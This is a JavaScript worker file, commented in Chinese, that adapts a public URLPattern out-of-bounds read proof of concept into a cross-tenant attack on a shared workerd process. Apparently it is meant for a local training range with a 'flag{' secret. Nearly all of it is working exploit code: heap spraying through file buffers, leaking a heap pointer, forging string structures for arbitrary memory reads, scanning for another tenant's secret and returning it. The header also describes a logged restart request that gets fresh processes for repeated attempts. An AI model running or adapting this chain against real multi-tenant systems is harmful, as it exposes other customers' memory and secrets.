// ============================================================================
// tenant-b —— 攻击租户（URLPattern OOB 任意读原语 → 跨租户堆扫描）
// ----------------------------------------------------------------------------
// 基于公开 PoC（yardenporat353/WhenAgenticGlueMeltsPOCs，commit 34acae89，
// urlpattern-oob-arbitrary-read-POC）改造：
//   - 保留完整利用链：堆喷(fwrite/ftruncate 原生堆) → 隔一个释放防合并 →
//     nameList 落洞 → URLPattern.exec OOB 读 → 泄露堆指针 → 定位相邻文件 →
//     伪造 kj::String{ptr,size,disposer} 任意读
//   - 改造点：不再扫自己写的 marker，而是扫描 tenant-a 写入同进程堆的
//     秘密布局 [MAGIC(8)][LEN(1)][SECRET]，命中后用任意读还原 SECRET 字符串。
//
// 前提（即漏洞模型的"缺陷"）：两个 service 跑在同一个 workerd 进程，
// 共享同一个 tcmalloc 堆；V8 cage / MPK 对 native 堆无效（AgentS²Range-3 N5）。
//
// 仅用于本地内网靶场：只做"读"，不做控制流劫持/写利用（合规红线）。
//
// 未命中处理（接手修复，对应诊断 D05）：公开 PoC 的统计性利用靠"全新进程"首发
// （实测全新进程首发约 50%，同一进程不重启连续重试 0/6——失败的那次喷射已经把堆
// 布局污染）。原版靶场靠 attack.sh 在宿主机 kill/重启 workerd，外部攻方没有这个权限。
// 现改为：未命中时先返回失败响应，并往 workerd 日志打印一行带 key 的受控重启请求
//   [restart-request] key=<RESTART_KEY> reason=...
// 容器内 supervisor 看到后延迟 1 秒（让响应先送达）SIGKILL 并拉起新进程——攻方的下一次
// /store + /attack 就是全新进程首发。不在 isolate 里调 process.exit：实测 workerd 请求内的
// process.exit 并不结束进程（响应送达后再调用直接被忽略）。
// ============================================================================
import fs from 'node:fs';

// === 目标特征（与 tenant-a.js 布局一致）===
const MAGIC_STR = 'TENANTA!';
const MAGIC = (() => {
  let v = 0n;
  for (let i = 7; i >= 0; i--) v = (v << 8n) | BigInt(MAGIC_STR.charCodeAt(i));
  return v; // 小端 uint64
})();
const PROBE_BYTE = MAGIC_STR.charCodeAt(1); // 'E'=0x45，探测相邻文件用

// === 尺寸配置（同公开 PoC）===
const BUFFER_SIZE = 0x12000;
const NUM_GROUPS = (0x12000 / 24) - 1;

let patternParts = [];
for (let i = 0; i < NUM_GROUPS; i++) patternParts.push(`:g${i}`);
const PATTERN_STRING = '/' + patternParts.join('/') + '/((?<foo>x))';

let urlParts = [];
for (let i = 0; i < NUM_GROUPS; i++) urlParts.push(i.toString());
const TEST_URL = '/' + urlParts.join('/') + '/x';

let urlPattern1 = null;
let leakedHeapPtr = null;
let globalFillHolesFileCounter = 0;
const CONTROLLED_SIZE = 0x10n;

function fillHoles(count, size) {
  const files = [];
  for (let i = 0; i < count; i++) {
    const path = `/tmp/hole_${globalFillHolesFileCounter++}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, size);
    files.push({ fd, path });
  }
  return files;
}

function sprayFilesWithControlledSize(count = 500) {
  let sprayedFiles = [];
  const data = new Uint8Array(24);
  const dv = new DataView(data.buffer);
  dv.setBigUint64(0, 0n, true);
  dv.setBigUint64(8, CONTROLLED_SIZE, true);
  dv.setBigUint64(16, 0n, true);
  for (let i = 0; i < count; i++) {
    const path = `/tmp/spray_${i}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, BUFFER_SIZE);
    fs.writeSync(fd, data, 0, 24, 0);
    sprayedFiles.push({ fd, path, index: i });
  }
  return sprayedFiles;
}

function freeFiles(files) {
  for (let i = 0; i < files.length; i++) {
    fs.closeSync(files[i].fd);
    fs.unlinkSync(files[i].path);
  }
}

function createPattern() {
  urlPattern1 = new URLPattern({ pathname: PATTERN_STRING });
  return urlPattern1;
}

function trigger() {
  const result = urlPattern1.exec({ pathname: TEST_URL });
  const keys = Object.keys(result.pathname.groups);
  const oobKey = keys[NUM_GROUPS + 1];
  const oobBytes = new Uint8Array(8);
  for (let i = 0; i < 8; i++) oobBytes[i] = oobKey.charCodeAt(i);
  return oobBytes;
}

function allocateBuffers(count = 500) {
  const files = [];
  for (let i = 0; i < count; i++) {
    const path = `/tmp/stage9_${i}.bin`;
    const fd = fs.openSync(path, 'w');
    fs.ftruncateSync(fd, BUFFER_SIZE);
    files.push({ path, fd });
  }
  return files;
}

function checkHeapPtr(oobBytes) {
  const ptr = new DataView(oobBytes.buffer).getBigUint64(0, true);
  console.log(`[Stage10] leaked ptr: 0x${ptr.toString(16)}`);
  if (ptr === 0n) return { success: false, error: 'NULL_POINTER' };
  if (oobBytes[6] !== 0 || oobBytes[7] !== 0) return { success: false, error: 'INVALID_POINTER', ptr };
  if (oobBytes[3] >= 0x80 || oobBytes[4] >= 0x80) return { success: false, error: 'CORRUPTED_POINTER', ptr };
  leakedHeapPtr = ptr;
  return { success: true, ptr };
}

function heapBounds(ptr) {
  const oneGBMask = ~0x3FFFFFFFn;
  return { heapBase: ptr & oneGBMask, heapEnd: (ptr & oneGBMask) + 0x40000000n };
}

// === 扫描 tenant-a 的秘密魔数（原 PoC findMarkerAddress 的跨租户版）===
function readUint64At(adjacentFiles2, addr) {
  const testData = new Uint8Array(24);
  const testDv = new DataView(testData.buffer);
  testDv.setBigUint64(0, addr, true);
  testDv.setBigUint64(8, 9n, true);
  testDv.setBigUint64(16, 0n, true);
  for (const { fd } of adjacentFiles2) fs.writeSync(fd, testData, 0, 24, 0);
  const result = urlPattern1.exec({ pathname: TEST_URL });
  const keys = Object.keys(result.pathname.groups);
  const data = keys[NUM_GROUPS + 1] || '';
  const buf = new Uint8Array(8);
  for (let i = 0; i < 8; i++) buf[i] = data.charCodeAt(i);
  return new DataView(buf.buffer).getBigUint64(0, true);
}

function findSecretAddress(adjacentFiles2, heapEnd, heapBase) {
  const STEP = 0x200000n; // 2MB 步进；tenant-a 每 4KB 页首有魔数，必命中
  let scanned = 0;
  for (let addr = heapEnd - STEP; addr >= heapBase; addr -= STEP) {
    const value = readUint64At(adjacentFiles2, addr);
    if (value === MAGIC) {
      console.log(`[scan] ✅ tenant-a MAGIC 命中 @ 0x${addr.toString(16)}（第 ${scanned} 次探测）`);
      return { success: true, secretAddr: addr };
    }
    scanned++;
  }
  return { success: false, error: 'SECRET_NOT_FOUND', scanned };
}

// === 探测哪个文件缓冲与 nameList 相邻（原 PoC probeAdjacentFile，探测字节改为 'E'）===
function probeAdjacentFile(adjacentFiles2, secretAddr) {
  function probeWithFile(fileIndex, addr) {
    const testData = new Uint8Array(24);
    const testDv = new DataView(testData.buffer);
    testDv.setBigUint64(0, addr, true);
    testDv.setBigUint64(8, 2n, true);
    testDv.setBigUint64(16, 0n, true);
    fs.writeSync(adjacentFiles2[fileIndex].fd, testData, 0, 24, 0);
    const result = urlPattern1.exec({ pathname: TEST_URL });
    const keys = Object.keys(result.pathname.groups);
    const data = keys[NUM_GROUPS + 1] || '';
    return data.length > 0 ? data.charCodeAt(0) : 0;
  }

  const baseline = new Uint8Array(24);
  const bdv = new DataView(baseline.buffer);
  bdv.setBigUint64(0, secretAddr, true);
  bdv.setBigUint64(8, 2n, true);
  bdv.setBigUint64(16, 0n, true);
  for (const { fd } of adjacentFiles2) fs.writeSync(fd, baseline, 0, 24, 0);

  for (let i = 0; i < adjacentFiles2.length; i++) {
    const b = probeWithFile(i, secretAddr + 1n);
    fs.writeSync(adjacentFiles2[i].fd, baseline, 0, 24, 0);
    if (b === PROBE_BYTE) {
      console.log(`[probe] ✅ 相邻文件 index=${i}（byte=0x${b.toString(16)}）`);
      return { success: true, adjacentFd: adjacentFiles2[i].fd };
    }
  }
  return { success: false, error: 'ADJACENT_FILE_NOT_FOUND' };
}

// === 任意读（原 PoC arbitraryRead，未改动）===
function arbitraryRead(adjacentFd, address, size) {
  const req = new Uint8Array(24);
  const dv = new DataView(req.buffer);
  dv.setBigUint64(0, address, true);
  dv.setBigUint64(8, BigInt(size) + 1n, true);
  dv.setBigUint64(16, 0n, true);
  fs.writeSync(adjacentFd, req, 0, 24, 0);
  const result = urlPattern1.exec({ pathname: TEST_URL });
  const keys = Object.keys(result.pathname.groups);
  return keys[NUM_GROUPS + 1] || '';
}

// === 主链（同公开 PoC setupExploit 的 12 个阶段）===
function setupExploit() {
  fillHoles(150, BUFFER_SIZE);
  let sprayedFiles = sprayFilesWithControlledSize(1000);
  const keep = [];
  for (let i = 0; i < sprayedFiles.length; i++) {
    if (i % 2 === 0) { fs.closeSync(sprayedFiles[i].fd); fs.unlinkSync(sprayedFiles[i].path); }
    else keep.push(sprayedFiles[i]);
  }
  sprayedFiles = keep;
  fillHoles(150, BUFFER_SIZE);
  createPattern();
  fillHoles(1000, BUFFER_SIZE);
  freeFiles(sprayedFiles);

  const oobBytes = trigger();
  const checkResult = checkHeapPtr(oobBytes);
  if (!checkResult.success) return checkResult;

  const { heapBase, heapEnd } = heapBounds(checkResult.ptr);
  const adjacentFiles2 = allocateBuffers(500);

  const found = findSecretAddress(adjacentFiles2, heapEnd, heapBase);
  if (!found.success) return found;

  const probe = probeAdjacentFile(adjacentFiles2, found.secretAddr);
  if (!probe.success) return probe;

  return { success: true, ptr: checkResult.ptr, heapEnd, secretAddr: found.secretAddr, adjacentFd: probe.adjacentFd };
}

export default {
  async fetch(request, env, _ctx) {
    const url = new URL(request.url);
    if (url.pathname === '/health') {
      return new Response(JSON.stringify({ tenant: 'b', status: 'alive' }, null, 2));
    }
    if (url.pathname !== '/attack') {
      return new Response(JSON.stringify({ error: 'not found' }), { status: 404 });
    }

    console.log(`\n${'='.repeat(70)}\n  tenant-b 跨租户堆扫描（URLPattern OOB → 任意读）\n${'='.repeat(70)}`);
    const t0 = Date.now();
    const r = setupExploit();

    if (!r.success) {
      // 受控重启请求（见文件头说明）：key 是仅本 worker 可见的 text binding，攻方伪造不了
      console.log(`[restart-request] key=${env.RESTART_KEY || ''} reason=tenant-b-miss:${r.error || 'SETUP_FAILED'}`);
      return new Response(JSON.stringify({
        status: r.error || 'SETUP_FAILED',
        hint: '统计性利用：堆布局未对齐。运行时将在约 1 秒后自动重启为全新进程；请轮询 /health，等 instance 字段变化（或短暂不可用后恢复）后重新调用 tenant-a /store 再重放',
        ptr: r.ptr ? '0x' + r.ptr.toString(16) : null,
      }, null, 2), { status: 500, headers: { 'Content-Type': 'application/json' } });
    }

    // 读出 [MAGIC][LEN][SECRET]
    const raw = arbitraryRead(r.adjacentFd, r.secretAddr, 8 + 1 + 64);
    const len = raw.charCodeAt(8);
    const secret = raw.slice(9, 9 + len);
    const ok = secret.length === len && len > 0 && secret.startsWith('flag{');

    console.log(`[result] secretAddr=0x${r.secretAddr.toString(16)} len=${len} secret=${secret} ${ok ? '✅' : '❌'}`);

    return new Response(JSON.stringify({
      status: ok ? 'cross-tenant-read' : 'READ_MISMATCH',
      leakedHeapPtr: '0x' + r.ptr.toString(16),
      secretAddr: '0x' + r.secretAddr.toString(16),
      secretLen: len,
      secret: secret,
      elapsedMs: Date.now() - t0,
    }, null, 2), { status: ok ? 200 : 500, headers: { 'Content-Type': 'application/json' } });
  },
};
